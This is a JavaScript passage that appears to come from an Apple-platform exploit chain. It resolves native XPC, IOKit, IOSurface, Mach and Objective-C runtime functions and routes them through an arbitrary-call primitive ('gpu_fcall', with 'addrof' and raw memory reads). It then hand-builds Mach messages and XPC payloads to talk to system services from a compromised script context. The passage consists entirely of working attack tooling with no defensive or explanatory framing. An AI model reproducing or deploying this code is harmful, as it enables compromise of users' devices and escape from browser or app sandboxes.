  let THREAD_POLICY_SET = func_resolve("thread_policy_set");
  let PTHREAD_MUTEX_INIT = func_resolve("pthread_mutex_init");
  let PTHREAD_MUTEX_LOCK = func_resolve("pthread_mutex_lock");
  let PTHREAD_MUTEX_UNLOCK = func_resolve("pthread_mutex_unlock");
  let ULOCK_WAIT = func_resolve("__ulock_wait");
  let ULOCK_WAKE = func_resolve("__ulock_wake");
  let SYSCTLBYNAME = func_resolve("sysctlbyname");
  let IOSERVICEMATCHING = func_resolve("IOServiceMatching");
  let IOSERVICEGETMATCHINGSERVICE = func_resolve("IOServiceGetMatchingService");
  let IOSERVICEOPEN = func_resolve("IOServiceOpen");
  let IOSERVICECLOSE = func_resolve("IOServiceClose");
  let IOCONNECTCALLSTRUCTMETHOD = func_resolve("IOConnectCallStructMethod");
  let OBJC_GETCLASS = func_resolve("objc_getClass");
  let OBJC_MSGSEND = func_resolve("objc_msgSend");
  let OBJC_ALLOC = func_resolve("objc_alloc");
  let OBJC_ALLOC_INIT = func_resolve("objc_alloc_init");
  let SEL_REGISTERNAME = func_resolve("sel_registerName");
  let CFDICTIONARYCREATEMUTABLE = func_resolve("CFDictionaryCreateMutable");
  let CFDICTIONARYSETVALUE = func_resolve("CFDictionarySetValue");
  let CFNUMBERCREATE = func_resolve("CFNumberCreate");
  let CFRELEASE = func_resolve("CFRelease");
  let CFSHOW = func_resolve("CFShow");
  let CFSTRINGCREATEWITHCSTRING = func_resolve("CFStringCreateWithCString");
  let CFSTRINGCREATEWITHBYTES = func_resolve("CFStringCreateWithBytes");
  let kCFStringEncodingUTF16LE = 0x1400n;
  let IOSURFACECREATE = func_resolve("IOSurfaceCreate");
  let IOSURFACEGETBASEADDRESS = func_resolve("IOSurfaceGetBaseAddress");
  let IOSURFACEPREFETCHPAGES = func_resolve("IOSurfacePrefetchPages");
  let IOSURFACEGETID = func_resolve("IOSurfaceGetID");
  let kCFAllocatorDefault = uread64(func_resolve("kCFAllocatorDefault"));
  let kCFStringEncodingUTF8 = 0x08000100n;
  let kCFTypeDictionaryKeyCallBacks = func_resolve("kCFTypeDictionaryKeyCallBacks");
  let kCFTypeDictionaryValueCallBacks = func_resolve("kCFTypeDictionaryValueCallBacks");
  let kIOSurfaceAllocSize = uread64(func_resolve("kIOSurfaceAllocSize"));
  let selector_evaluateScript = sel_registerName(get_cstring("evaluateScript:"));
  let selector_initWithTarget_selector_object = sel_registerName(get_cstring("initWithTarget:selector:object:"));
  let selector_invocationWithMethodSignature = sel_registerName(get_cstring("invocationWithMethodSignature:"));
  let selector_invoke = sel_registerName(get_cstring("invoke"));
  let selector_isFinished = sel_registerName(get_cstring("isFinished"));
  let selector_methodSignatureForSelector = sel_registerName(get_cstring("methodSignatureForSelector:"));
  let selector_objectForKeyedSubscript = sel_registerName(get_cstring("objectForKeyedSubscript:"));
  let selector_release = sel_registerName(get_cstring("release"));
  let selector_retainCount = sel_registerName(get_cstring("retainCount"));
  let selector_setArgument_atIndex = sel_registerName(get_cstring("setArgument:atIndex:"));
  let selector_start = sel_registerName(get_cstring("start"));
  let cfstr_boxed_arr = create_cfstring(get_cstring("boxed_arr"));
  let cfstr_control_array = create_cfstring(get_cstring("control_array"));
  let cfstr_control_array_8 = create_cfstring(get_cstring("control_array_8"));
  let cfstr_func_offsets_array = create_cfstring(get_cstring("func_offsets_array"));
  let cfstr_isNaN = create_cfstring(get_cstring("isNaN"));
  let cfstr_rw_array = create_cfstring(get_cstring("rw_array"));
  let cfstr_rw_array_8 = create_cfstring(get_cstring("rw_array_8"));
  let cfstr_unboxed_arr = create_cfstring(get_cstring("unboxed_arr"));
  let invoke_class = objc_getClass("NSInvocation");
  let jsc_class = objc_getClass("JSContext");
  let nsthread_class = objc_getClass("NSThread");
  let XPC_RETAIN = func_resolve("xpc_retain");
  let XPC_BOOL_CREATE = func_resolve("xpc_bool_create");
  let XPC_RELEASE = func_resolve("xpc_release");
  let XPC_CONNECTION_CREATE_MACH_SERVICE = func_resolve("xpc_connection_create_mach_service");
  let XPC_CONNECTION_CANCEL = func_resolve("xpc_connection_cancel");
  let XPC_CONNECTION_SET_EVENT_HANDLER = func_resolve("xpc_connection_set_event_handler");
  let XPC_CONNECTION_ACTIVATE = func_resolve("xpc_connection_activate");
  let XPC_CONNECTION_SEND_MESSAGE_WITH_REPLY_SYNC = func_resolve("xpc_connection_send_message_with_reply_sync");
  let XPC_DICTIONARY_CREATE_EMPTY = func_resolve("xpc_dictionary_create_empty");
  let XPC_DICTIONARY_SET_VALUE = func_resolve("xpc_dictionary_set_value");
  let XPC_DICTIONARY_GET_UINT64 = func_resolve("xpc_dictionary_get_uint64");
  let XPC_DICTIONARY_SET_UINT64 = func_resolve("xpc_dictionary_set_uint64");
  let XPC_DICTIONARY_GET_INT64 = func_resolve("xpc_dictionary_get_int64");
  let XPC_ARRAY_CREATE_EMPTY = func_resolve("xpc_array_create_empty");
  let XPC_ARRAY_APPEND_VALUE = func_resolve("xpc_array_append_value");
  let XPC_UINT64_CREATE = func_resolve("xpc_uint64_create");
  let XPC_INT64_CREATE = func_resolve("xpc_int64_create");
  let XPC_DATA_CREATE = func_resolve("xpc_data_create");
  let XPC_DATA_CREATE_WITH_DISPATCH_DATA = func_resolve("xpc_data_create_with_dispatch_data");
  let XPC_STRING_CREATE = func_resolve("xpc_string_create");
  let XPC_UUID_CREATE = func_resolve("xpc_uuid_create");
  let XPC_NULL_CREATE = func_resolve("xpc_null_create");
  let XPC_ENDPOINT_CREATE = func_resolve("xpc_endpoint_create");
  let XPC_ENDPOINT_DISPOSE = func_resolve("xpc_endpoint_dispose");
  let XPC_CONNECTION_SEND_MESSAGE_WITH_REPLY = func_resolve("xpc_connection_send_message_with_reply");
  let IOSURFACE_CREATE_XPC_OBJECT = func_resolve("IOSurfaceCreateXPCObject");
  let MIG_GET_REPLY_PORT = func_resolve("mig_get_reply_port");
  let DISPATCH_DATA_CREATE = func_resolve("dispatch_data_create");
  function xpc_retain(object) {
    return gpu_fcall(XPC_RETAIN, object);
  }
  function xpc_bool_create(value) {
    return gpu_fcall(XPC_BOOL_CREATE, value);
  }
  function xpc_release(object) {
    return gpu_fcall(XPC_RELEASE, object);
  }
  function xpc_connection_cancel(object) {
    return gpu_fcall(XPC_CONNECTION_CANCEL, object);
  }
  function xpc_connection_create_mach_service(x0, x1, x2) {
    if (typeof x0 === "string") {
      x0 = get_cstring(x0);
    }
    return gpu_fcall(XPC_CONNECTION_CREATE_MACH_SERVICE, x0, x1, x2);
  }
  function xpc_connection_set_event_handler(x0, x1) {
    return gpu_fcall(XPC_CONNECTION_SET_EVENT_HANDLER, x0, x1);
  }
  function xpc_connection_activate(x0) {
    return gpu_fcall(XPC_CONNECTION_ACTIVATE, x0);
  }
  function xpc_connection_send_message_with_reply_sync(connection, message) {
    return gpu_fcall(XPC_CONNECTION_SEND_MESSAGE_WITH_REPLY_SYNC, connection, message);
  }
  function xpc_dictionary_create_empty() {
    return gpu_fcall(XPC_DICTIONARY_CREATE_EMPTY);
  }
  function xpc_dictionary_set_value(dict, key, value) {
    if (typeof key === "string") {
      key = get_cstring(key);
    }
    return gpu_fcall(XPC_DICTIONARY_SET_VALUE, dict, key, value);
  }
  function xpc_dictionary_get_uint64(dict, key) {
    if (typeof key === "string") {
      key = get_cstring(key);
    }
    return gpu_fcall(XPC_DICTIONARY_GET_UINT64, dict, key);
  }
  function xpc_dictionary_set_uint64(dict, key, value) {
    if (typeof key === "string") {
      key = get_cstring(key);
    }
    return gpu_fcall(XPC_DICTIONARY_SET_UINT64, dict, key, value);
  }
  function xpc_dictionary_get_int64(dict, key) {
    if (typeof key === "string") {
      key = get_cstring(key);
    }
    return gpu_fcall(XPC_DICTIONARY_GET_INT64, dict, key);
  }
  function xpc_array_create_empty() {
    return gpu_fcall(XPC_ARRAY_CREATE_EMPTY);
  }
  function xpc_array_append_value(array, value) {
    return gpu_fcall(XPC_ARRAY_APPEND_VALUE, array, value);
  }
  function xpc_uint64_create(value) {
    if (typeof value == "number") {
      value = BigInt(value);
    }
    return gpu_fcall(XPC_UINT64_CREATE, value);
  }
  function xpc_int64_create(value) {
    if (typeof value == "number") {
      value = BigInt(value);
    }
    return gpu_fcall(XPC_INT64_CREATE, value);
  }
  function xpc_data_create(bytes, length) {
    return gpu_fcall(XPC_DATA_CREATE, bytes, length);
  }
  function xpc_data_create_with_dispatch_data(ddata) {
    return gpu_fcall(XPC_DATA_CREATE_WITH_DISPATCH_DATA, ddata);
  }
  function xpc_string_create(string) {
    if (typeof string === "string") {
      string = get_cstring(string);
    }
    return gpu_fcall(XPC_STRING_CREATE, string);
  }
  function xpc_uuid_create(uuid) {
    if (typeof uuid === "object") {
      uuid = wc_uread64(addrof(uuid).add(0x10n));
    }
    if (integrated) {
      uuid = gpuCopyBuffer(uuid, 0x10n);
    }
    return gpu_fcall(XPC_UUID_CREATE, uuid);
  }
  function xpc_null_create() {
    return gpu_fcall(XPC_NULL_CREATE);
  }
  function xpc_endpoint_create(conn) {
    return gpu_fcall(XPC_ENDPOINT_CREATE, conn);
  }
  function xpc_endpoint_dispose(conn) {
    return gpu_fcall(XPC_ENDPOINT_DISPOSE, conn);
  }
  function xpc_connection_send_message_with_reply(a, b, c, d) {
    return gpu_fcall(XPC_CONNECTION_SEND_MESSAGE_WITH_REPLY, a, b, c, d);
  }
  function IOSurfaceCreateXPCObject(surface) {
    return gpu_fcall(IOSURFACE_CREATE_XPC_OBJECT, surface);
  }
  function mig_get_reply_port() {
    return gpu_fcall(MIG_GET_REPLY_PORT);
  }
  function dispatch_data_create(buffer, size, queue, destructor) {
    return gpu_fcall(DISPATCH_DATA_CREATE, buffer, size, queue, destructor);
  }
  let MACH_MSG_TIMEOUT_NONE = 0n;
  let MACH_PORT_RIGHT_SEND = 0n;
  let MACH_PORT_RIGHT_RECEIVE = 1n;
  let MACH_PORT_RIGHT_SEND_ONCE = 2n;
  let MACH_PORT_RIGHT_PORT_SET = 3n;
  let MACH_PORT_RIGHT_DEAD_NAME = 4n;
  let MACH_PORT_RIGHT_LABELH = 5n;
  let MACH_PORT_RIGHT_NUMBER = 6n;
  let MACH_MSG_TYPE_MOVE_RECEIVE = 16n;
  let MACH_MSG_TYPE_MOVE_SEND = 17n;
  let MACH_MSG_TYPE_MOVE_SEND_ONCE = 18n;
  let MACH_MSG_TYPE_COPY_SEND = 19n;
  let MACH_MSG_TYPE_MAKE_SEND = 20n;
  let MACH_MSG_TYPE_MAKE_SEND_ONCE = 21n;
  let MACH_MSG_TYPE_COPY_RECEIVE = 22n;
  let MACH_MSG_TYPE_DISPOSE_RECEIVE = 24n;
  let MACH_MSG_TYPE_DISPOSE_SEND = 25n;
  let MACH_MSG_TYPE_DISPOSE_SEND_ONCE = 26n;
  let MACH_MSG_PORT_DESCRIPTOR = 0n;
  let MACH_MSG_OOL_DESCRIPTOR = 1n;
  let MACH_MSG_OOL_PORTS_DESCRIPTOR = 2n;
  let MACH_MSG_OOL_VOLATILE_DESCRIPTOR = 3n;
  let MACH_MSG_GUARDED_PORT_DESCRIPTOR = 4n;
  let MACH_MSG_OPTION_NONE = 0x00000000n;
  let MACH_MSG_STRICT_REPLY = 0x00000200n;
  let MACH_SEND_MSG = 0x00000001n;
  let MACH_RCV_MSG = 0x00000002n;
  let MACH_RCV_LARGE = 0x00000004n;
  let MACH_RCV_LARGE_IDENTITY = 0x00000008n;
  let MACH_SEND_TIMEOUT = 0x00000010n;
  let MACH_SEND_OVERRIDE = 0x00000020n;
  let MACH_SEND_INTERRUPT = 0x00000040n;
  let MACH_SEND_NOTIFY = 0x00000080n;
  let MACH_SEND_ALWAYS = 0x00010000n;
  let MACH_SEND_FILTER_NONFATAL = 0x00010000n;
  let MACH_SEND_TRAILER = 0x00020000n;
  let MACH_SEND_NOIMPORTANCE = 0x00040000n;
  let MACH_SEND_NODENAP = null && MACH_SEND_NOIMPORTANCE;
  let MACH_SEND_IMPORTANCE = 0x00080000n;
  let MACH_SEND_SYNC_OVERRIDE = 0x00100000n;
  let MACH_SEND_PROPAGATE_QOS = 0x00200000n;
  let MACH_SEND_SYNC_USE_THRPRI = null && MACH_SEND_PROPAGATE_QOS;
  let MACH_SEND_KERNEL = 0x00400000n;
  let MACH_SEND_SYNC_BOOTSTRAP_CHECKIN = 0x00800000n;
  let MACH_RCV_TIMEOUT = 0x00000100n;
  let MACH_RCV_NOTIFY = 0x00000000n;
  let MACH_RCV_INTERRUPT = 0x00000400n;
  let MACH_RCV_VOUCHER = 0x00000800n;
  let MACH_RCV_OVERWRITE = 0x00000000n;
  let MACH_RCV_GUARDED_DESC = 0x00001000n;
  let MACH_RCV_SYNC_WAIT = 0x00004000n;
  let MACH_RCV_SYNC_PEEK = 0x00008000n;
  let MACH_MSGH_BITS_ZERO = 0x00000000n;
  let MACH_MSGH_BITS_REMOTE_MASK = 0x0000001fn;
  let MACH_MSGH_BITS_LOCAL_MASK = 0x00001f00n;
  let MACH_MSGH_BITS_VOUCHER_MASK = 0x001f0000n;
  let MACH_MSGH_BITS_PORTS_MASK = MACH_MSGH_BITS_REMOTE_MASK | MACH_MSGH_BITS_LOCAL_MASK | MACH_MSGH_BITS_VOUCHER_MASK;
  let MACH_MSGH_BITS_COMPLEX = 0x80000000n;
  let MACH_MSGH_BITS_USER = 0x801f1f1fn;
  let MACH_MSGH_BITS_RAISEIMP = 0x20000000n;
  let MACH_MSGH_BITS_DENAP = null && MACH_MSGH_BITS_RAISEIMP;
  let MACH_MSGH_BITS_IMPHOLDASRT = 0x10000000n;
  let MACH_MSGH_BITS_DENAPHOLDASRT = null && MACH_MSGH_BITS_IMPHOLDASRT;
  let MACH_MSGH_BITS_CIRCULAR = 0x10000000n;
  let MACH_MSGH_BITS_USED = 0xb01f1f1fn;
  let MACH_MSG_PHYSICAL_COPY = 0n;
  let MACH_MSG_VIRTUAL_COPY = 1n;
  let MACH_MSG_ALLOCATE = 2n;
  let MACH_MSG_OVERWRITE = 3n;
  let MACH_MSG_KALLOC_COPY_T = 4n;
  let MACH_SEND_TIMED_OUT = 0x10000004n;
  function MACH_MSGH_BITS(remote, local) {
    return remote | local << 8n;
  }
  function MACH_MSGH_BITS_SET_PORTS(remote, local, voucher) {
    return remote & MACH_MSGH_BITS_REMOTE_MASK | local << 8n & MACH_MSGH_BITS_LOCAL_MASK | voucher << 16n & MACH_MSGH_BITS_VOUCHER_MASK;
  }
  function MACH_MSGH_BITS_SET(remote, local, voucher, other) {
    return MACH_MSGH_BITS_SET_PORTS(remote, local, voucher) | other & ~MACH_MSGH_BITS_PORTS_MASK;
  }
  let mach_msg_header_t = {
    "msgh_bits": [UINT32_BITSIZE, 0x0n],
    "msgh_size": [UINT32_BITSIZE, 0x4n],
    "msgh_remote_port": [UINT32_BITSIZE, 0x8n],
    "msgh_local_port": [UINT32_BITSIZE, 0xcn],
    "msgh_voucher_port": [UINT32_BITSIZE, 0x10n],
    "msgh_id": [UINT32_BITSIZE, 0x14n],
    "_size": 0x18n
  };
  let mach_msg_body_t = {
    "msgh_descriptor_count": [UINT32_BITSIZE, 0x0n],
    "_size": 0x4n
  };
  let mach_msg_port_descriptor_t = {
    "name": [UINT32_BITSIZE, 0x0n],
    "pad1": [UINT32_BITSIZE, 0x4n],
    "pad2": [UINT16_BITSIZE, 0x8n],
    "disposition": [UINT8_BITSIZE, 0xan],
    "type": [UINT8_BITSIZE, 0xbn],
    "_size": 0xcn
  };
  let mach_msg_ool_descriptor_t = {
    "address": [UINT64_BITSIZE, 0x0n],
    "deallocate": [UINT8_BITSIZE, 0x8n],
    "copy": [UINT8_BITSIZE, 0x9n],
    "pad1": [UINT8_BITSIZE, 0xan],
    "type": [UINT8_BITSIZE, 0xbn],
    "size": [UINT32_BITSIZE, 0xcn],
    "_size": 0x10n
  };
  function mach_msg_header_set(msg, field, val) {
    struct_field_set(mach_msg_header_t, msg, field, val);
  }
  function mach_msg_body_set(msg, field, val) {
    struct_field_set(mach_msg_body_t, msg, field, val);
  }
  function mach_msg_port_descriptor_set(msg, field, val) {
    struct_field_set(mach_msg_port_descriptor_t, msg, field, val);
  }
  function mach_msg_ool_descriptor_set(msg, field, val) {
    struct_field_set(mach_msg_ool_descriptor_t, msg, field, val);
  }
  let OXPC_TYPE_NULL = 0x1000n;
  let OXPC_TYPE_BOOL = 0x2000n;
  let OXPC_TYPE_INT64 = 0x3000n;
  let OXPC_TYPE_UINT64 = 0x4000n;
  let OXPC_TYPE_DATA = 0x8000n;
  let OXPC_TYPE_OOL_DATA = 0x8001n;
  let OXPC_TYPE_STRING = 0x9000n;
  let OXPC_TYPE_UUID = 0xa000n;
  let OXPC_TYPE_MACH_SEND = 0xd000n;
  let OXPC_TYPE_ARRAY = 0xe000n;
  let OXPC_TYPE_DICTIONARY = 0xf000n;
  let OXPC_TYPE_INVALID = 0xbaadn;
  let oxpc_arbitrary_size_limit = 0x50000000;
  function round_up_32(base, unit) {
    return base + (unit - 1n) & ~(unit - 1n);
  }
  let oxpc_dictionary_serialized_t = {
    "type": [UINT32_BITSIZE, 0x0n],
    "byte_count": [UINT32_BITSIZE, 0x4n],
    "count": [UINT32_BITSIZE, 0x8n],
    "_size": 0xcn
  };
  let oxpc_null_t = {
    "type": [UINT32_BITSIZE, 0x0n],
    "_size": 0x4n
  };
  function xpcjs_lookup(service_name) {
    let service_port_ptr = new_uint64_t();
    let bootstrap_port = 0x807n;
    let kr = bootstrap_look_up(bootstrap_port, get_cstring(service_name), service_port_ptr);
    if (kr != KERN_SUCCESS) {
      return MACH_PORT_NULL;
    }
    let service_port = uread32(service_port_ptr);
    if (service_port == MACH_PORT_NULL) {
      return MACH_PORT_NULL;
    }
    return service_port;
  }
  function xpcjs_xpc_checkin(service_port, client_port_addr, reply_port_addr) {
    let kr = mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, client_port_addr);
    if (kr != KERN_SUCCESS) {
      return kr;
    }
    kr = mach_port_insert_right(mach_task_self(), uread32(client_port_addr), uread32(client_port_addr), MACH_MSG_TYPE_MAKE_SEND);
    if (kr != KERN_SUCCESS) {
      return kr;
    }
    kr = mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, reply_port_addr);
    if (kr != KERN_SUCCESS) {
      return kr;
    }
    let msg_sz = mach_msg_header_t["_size"] + mach_msg_body_t["_size"] + mach_msg_port_descriptor_t["_size"] * 0x2n;
    let msg = calloc(1n, msg_sz);
    let hdr = msg;
    mach_msg_header_set(hdr, "msgh_bits", MACH_MSGH_BITS_SET(MACH_MSG_TYPE_COPY_SEND, 0n, 0n, MACH_MSGH_BITS_COMPLEX));
    mach_msg_header_set(hdr, "msgh_size", msg_sz);
    mach_msg_header_set(hdr, "msgh_remote_port", service_port);
    mach_msg_header_set(hdr, "msgh_id", 0x77303074n);
    let body = msg + mach_msg_header_t["_size"];
    mach_msg_body_set(body, "msgh_descriptor_count", 2n);
    let port_0 = body + mach_msg_body_t["_size"];
    mach_msg_port_descriptor_set(port_0, "name", uread32(client_port_addr));
    mach_msg_port_descriptor_set(port_0, "disposition", MACH_MSG_TYPE_MOVE_RECEIVE);
    mach_msg_port_descriptor_set(port_0, "type", MACH_MSG_PORT_DESCRIPTOR);
    let port_1 = port_0 + mach_msg_port_descriptor_t["_size"];
    mach_msg_port_descriptor_set(port_1, "name", uread32(reply_port_addr));
    mach_msg_port_descriptor_set(port_1, "disposition", MACH_MSG_TYPE_MAKE_SEND);
    mach_msg_port_descriptor_set(port_1, "type", MACH_MSG_PORT_DESCRIPTOR);
    kr = mach_msg(msg, MACH_SEND_MSG | MACH_MSG_OPTION_NONE, msg_sz, 0n, MACH_PORT_NULL, MACH_MSG_TIMEOUT_NONE, MACH_PORT_NULL);
    if (kr != KERN_SUCCESS) {
      return kr;
    }
    return KERN_SUCCESS;
  }
  function xpcjs_xpc_connect(service_name) {
    let connection = {};
    connection["client_port"] = new_uint64_t();
    connection["reply_port"] = new_uint64_t();
    let service_port = xpcjs_lookup(service_name);
    let kr = xpcjs_xpc_checkin(service_port, connection["client_port"], connection["reply_port"]);
    mach_port_deallocate(mach_task_self(), service_port);
    if (kr != KERN_SUCCESS) {
      LOG(`Failed to connect to ${service_name}, kr: ${kr.hex()}`);
      return null;
    }
    connection["client_port"] = uread32(connection["client_port"]);
    connection["reply_port"] = uread32(connection["reply_port"]);
    return connection;
  }
  function oxpc_check_type(obj, type) {
    if (obj["type"] != type) {
      ERROR(`type mismatch: ${type} ${obj["type"]}`);
    }
  }
  function oxpc_dictionary_alloc() {
    let dict = {};
    dict["type"] = OXPC_TYPE_DICTIONARY;
    dict["count"] = 0n;
    dict["serialized_size"] = 0n;
    dict["keys"] = [];
    dict["values"] = [];
    return dict;
  }
  function oxpc_null_alloc() {
    let obj = {};
    obj["type"] = OXPC_TYPE_NULL;
    return obj;
  }
  function oxpc_dictionary_append(dict, key, value) {
    oxpc_check_type(dict, OXPC_TYPE_DICTIONARY);
    if (dict["count"] > oxpc_arbitrary_size_limit) {
      ERROR("oxpc dictionary grew too large");
    }
    dict["count"] += 0x1n;
    dict["keys"].push(strdup(key));
    dict["values"].push(value);
  }
  function oxpc_dictionary_type_descriptor() {
    let desc = {};
    desc["serialized_size"] = function (dict) {
      oxpc_check_type(dict, OXPC_TYPE_DICTIONARY);
      if (dict["serialized_size"] != 0n) {
        return dict["serialized_size"];
      }
      let total = 0n;
      for (let i = 0n; i < dict["count"]; i++) {
        let key_size = round_up_32(strlen(dict["keys"][i]) + 1n, 4n);
        let value_size = oxpc_object_serialized_size(dict["values"][i]);
        if (key_size > oxpc_arbitrary_size_limit) {
          ERROR("dictionary key too large for serialization");
        }
        if (value_size > oxpc_arbitrary_size_limit) {
          ERROR("dictionary value too large for serialization");
        }
        if (total > oxpc_arbitrary_size_limit) {
          ERROR("dictionary too large for serialization");
        }
        total += key_size + value_size;
      }
      dict["serialized_size"] = oxpc_dictionary_serialized_t["_size"] + total;
      return dict["serialized_size"];
    };
    desc["serialize_to_buffer"] = function (dict, buffer, ports) {
      oxpc_check_type(dict, OXPC_TYPE_DICTIONARY);
      let serialized_dict = buffer;
      struct_field_set(oxpc_dictionary_serialized_t, serialized_dict, "type", dict["type"]);
      struct_field_set(oxpc_dictionary_serialized_t, serialized_dict, "byte_count", oxpc_object_serialized_size(dict) - 0x8n);
      struct_field_set(oxpc_dictionary_serialized_t, serialized_dict, "count", dict["count"]);
      let dict_buffer = serialized_dict + oxpc_dictionary_serialized_t["_size"];
      for (let i = 0n; i < dict["count"]; i++) {
        let key_size = strlen(dict["keys"][i]) + 1n;
        memcpy(dict_buffer, dict["keys"][i], key_size);
        key_size = round_up_32(key_size, 4n);
        dict_buffer += key_size;
        let value_size = oxpc_object_serialized_size(dict["values"][i]);
        oxpc_object_serialize_to_buffer(dict["values"][i], dict_buffer, ports);
        dict_buffer += value_size;
      }
    };
    return desc;
  }
  function oxpc_null_type_descriptor() {
    let desc = {};
    desc["serialized_size"] = function (obj) {
      oxpc_check_type(obj, OXPC_TYPE_NULL);
      return oxpc_null_t["_size"];
    };
    desc["serialize_to_buffer"] = function (obj, buffer, ports) {
      oxpc_check_type(obj, OXPC_TYPE_NULL);
      uwrite_bitsize(buffer, OXPC_TYPE_NULL, 32n);
    };
    return desc;
  }
  function oxpc_get_type_descriptor(obj) {
    switch (obj["type"]) {
      case OXPC_TYPE_STRING:
        return oxpc_string_type_descriptor;
      case OXPC_TYPE_INT64:
        return oxpc_int64_type_descriptor;
      case OXPC_TYPE_UINT64:
        return oxpc_uint64_type_descriptor;
      case OXPC_TYPE_ARRAY:
        return oxpc_array_type_descriptor;
      case OXPC_TYPE_DICTIONARY:
        return oxpc_dictionary_type_descriptor();
      case OXPC_TYPE_OOL_DATA:
        return oxpc_ool_data_type_descriptor;
      case OXPC_TYPE_UUID:
        return oxpc_uuid_type_descriptor;
      case OXPC_TYPE_MACH_SEND:
        return oxpc_mach_send_type_descriptor;
      case OXPC_TYPE_DATA:
        return oxpc_data_type_descriptor;
      case OXPC_TYPE_NULL:
        return oxpc_null_type_descriptor();
      case OXPC_TYPE_INVALID:
        return oxpc_invalid_type_descriptor;
      default:
        ERROR("unrecognized oxpc type");
    }
    return NULL;
  }
  function oxpc_object_serialized_size(obj) {
    let desc = oxpc_get_type_descriptor(obj);
    return desc["serialized_size"](obj);
  }
  function oxpc_object_serialize_to_buffer(obj, buffer, ports) {
    oxpc_get_type_descriptor(obj)["serialize_to_buffer"](obj, buffer, ports);
  }
  function oxpc_port_list_alloc() {
    let list = {};
    list["count"] = 0n;
    list["ports"] = [];
    return list;
  }
  function oxpc_port_list_append(list, port) {
    if (list["count"] > oxpc_arbitrary_size_limit) {
      ERROR("oxpc_ports_list too large");
    }
    list["count"] += 0x1n;
    list["ports"].push(port);
  }
  function oxpc_object_serialize_with_header(obj) {
    let total_size = oxpc_object_serialized_size(obj);
    if (total_size > oxpc_arbitrary_size_limit) {
      ERROR("oxpc object too large to be serialized");
    }
    total_size += 8n;
    let buffer = calloc(1n, total_size);
    if (buffer == NULL) {
      ERROR("unable to allocate memory for serialized oxpc object");
    }
    memset(buffer, 0n, total_size);
    uwrite_bitsize(buffer, 0x40585043n, 32n);
    uwrite_bitsize(buffer + 0x4n, 0x5n, 32n);
    let ports = oxpc_port_list_alloc();
    oxpc_object_serialize_to_buffer(obj, buffer + 0x8n, ports);
    return {
      "buffer": buffer,
      "total_size": total_size,
      "ports": ports
    };
  }
  function oxpc_build_mach_message(serialized_payload, serialized_payload_size, body_ool, port_list, destination_port, reply_port) {
    let is_complex_message = false;
    if (port_list["count"] > 0n || body_ool) {
      is_complex_message = true;
    }
    let msg_body_size = mach_msg_header_t["_size"];
    if (is_complex_message) {
      msg_body_size += mach_msg_body_t["_size"];
    }
    if (body_ool != 0n) {
      msg_body_size += mach_msg_ool_descriptor_t["_size"];
    }
    if (is_complex_message) {
      msg_body_size += port_list["count"] * mach_msg_port_descriptor_t["_size"];
    }
    if (body_ool == 0n) {
      msg_body_size += serialized_payload_size;
    }
    let message = calloc(1n, msg_body_size + 0x100n);
    if (message == NULL) {
      ERROR("not enough memory to allocate mach message");
    }
    let hdr = message;
    let destination_disposition = 0n;
    if (destination_port != MACH_PORT_NULL) {
      destination_disposition = MACH_MSG_TYPE_COPY_SEND;
    }
    let reply_disposition = 0n;
    if (reply_port != MACH_PORT_NULL) {
      reply_disposition = MACH_MSG_TYPE_MAKE_SEND_ONCE;
    }
    let flag = 0n;
    if (is_complex_message) {
      flag = MACH_MSGH_BITS_COMPLEX;
    }
    mach_msg_header_set(hdr, "msgh_bits", MACH_MSGH_BITS_SET(destination_disposition, reply_disposition, 0n, flag));
    mach_msg_header_set(hdr, "msgh_size", msg_body_size);
    mach_msg_header_set(hdr, "msgh_remote_port", destination_port);
    mach_msg_header_set(hdr, "msgh_local_port", reply_port);
    mach_msg_header_set(hdr, "msgh_voucher_port", MACH_PORT_NULL);
    mach_msg_header_set(hdr, "msgh_id", 0x10000000n);
    let message_body = hdr + mach_msg_header_t["_size"];
    ;
    if (is_complex_message) {
      let body = message_body;
      mach_msg_body_set(body, "msgh_descriptor_count", port_list["count"]);
      if (body_ool != 0n) {
        mach_msg_body_set(body, "msgh_descriptor_count", port_list["count"] + 0x1n);
      }
      let next = body + mach_msg_body_t["_size"];
      if (body_ool != 0n) {
        let desc = next;
        mach_msg_ool_descriptor_set(desc, "address", serialized_payload);
        mach_msg_ool_descriptor_set(desc, "copy", MACH_MSG_VIRTUAL_COPY);
        mach_msg_ool_descriptor_set(desc, "deallocate", 0n);
        mach_msg_ool_descriptor_set(desc, "size", serialized_payload_size);
        mach_msg_ool_descriptor_set(desc, "type", MACH_MSG_OOL_DESCRIPTOR);
        next = desc + mach_msg_ool_descriptor_t["_size"];
      }
      let desc = next;
      for (let i = 0n; i < port_list["count"]; i++) {
        mach_msg_port_descriptor_set(desc, "name", port_list["ports"][i]);
        mach_msg_port_descriptor_set(desc, "disposition", MACH_MSG_TYPE_COPY_SEND);
        mach_msg_port_descriptor_set(desc, "type", MACH_MSG_PORT_DESCRIPTOR);
        desc += mach_msg_port_descriptor_t["_size"];
      }
      message_body = desc;
    }
    if (body_ool == 0n) {
      memcpy(message_body, serialized_payload, serialized_payload_size);
    }
    return {
      "message": message,
      "message_size": msg_body_size
    };
  }
